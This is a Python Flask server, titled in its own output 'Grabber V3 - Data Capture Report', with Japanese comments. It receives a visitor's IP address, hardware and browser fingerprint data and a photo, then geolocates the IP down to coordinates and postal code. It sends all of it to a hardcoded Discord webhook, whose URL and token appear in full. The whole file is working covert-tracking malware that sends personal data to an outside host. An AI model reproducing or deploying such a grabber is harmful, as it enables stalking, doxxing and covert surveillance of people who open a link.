import json, requests, os
from flask import Flask, render_template, request, jsonify
from datetime import datetime, timezone

app = Flask(__name__)

# --- 最終 Webhook 設定 ---
# ここを最新の URL に差し替えてください
RAW_URL = "https://discord.com/api/webhooks/1470215059950141552/GGyJ9oRYWXJp72bXufAnjyd-3Sr6wX_Gt11CigscyAfc56t1TnBoUdIQ7xjifhxU1UsN"
WEBHOOK_URL = os.environ.get("WEBHOOK_URL") or RAW_URL

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/upload', methods=['POST'])
def upload():
    try:
        info = json.loads(request.form.get('info', '{}'))
        photo_file = request.files.get('photo')
        target_ip = info.get('ip', 'Unknown')
        
        # IP-API (fields=66846719)
        geo = requests.get(f"http://ip-api.com/json/{target_ip}?fields=66846719", timeout=10).json()
        
        fields = [
            {"name": "🌐 [IP/回線詳細]", "value": f"IP: `{target_ip}`\nISP: `{geo.get('isp')}`\nAS: `{geo.get('as')}`\nモバイル: `{geo.get('mobile')}` / VPN: `{geo.get('proxy')}`", "inline": False},
            {"name": "📍 [詳細座標/住所]", "value": f"座標: `{geo.get('lat')}, {geo.get('lon')}`\n住所: `{geo.get('country')} {geo.get('regionName')} {geo.get('city')}`\nZip: `{geo.get('zip')}`", "inline": False},
            {"name": "💻 [ハードウェア]", "value": f"GPU: `{info.get('gpu')}`\nCPU: `{info.get('cores')}コア` / RAM: `{info.get('mem')}GB`", "inline": False},
            {"name": "🌍 [ブラウザ/環境]", "value": f"OS: `{info.get('os')}`\n言語: `{info.get('lang')}`\nChrome: `{info.get('is_chrome')}` / Safari: `{info.get('is_safari')}`\nbrowser: `{info.get('browser')}`", "inline": False},
            {"name": "🕵️ [固有識別]", "value": f"AudioID: `{info.get('audio_id')}`\nUserAgent: `{info.get('ua')}`", "inline": False}
        ]

        payload = {
            "content": "### 📸 [ULTRA FINAL 捕捉] ||@everyone||",
            "embeds": [{
                "title": "Grabber V3 - Data Capture Report",
                "color": 0xFFFFFF,
                "fields": fields,
                "timestamp": datetime.now(timezone.utc).isoformat()
            }]
        }

        # Discord 送信ロジックの安定化
        if photo_file:
            # 写真あり：multipart/form-data 形式
            files = {"file": ("c.jpg", photo_file.read(), "image/jpeg")}
            response = requests.post(WEBHOOK_URL, data={"payload_json": json.dumps(payload)}, files=files, timeout=20)
        else:
            # 写真なし：JSON 形式
            response = requests.post(WEBHOOK_URL, json=payload, timeout=20)
        
        # デバッグ用：Render のログにステータスを出力
        print(f"Webhook Response: {response.status_code}")
        
        return jsonify({"status": "ok"})
    except Exception as e:
        print(f"Error: {str(e)}")
        return jsonify({"status": "error"}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)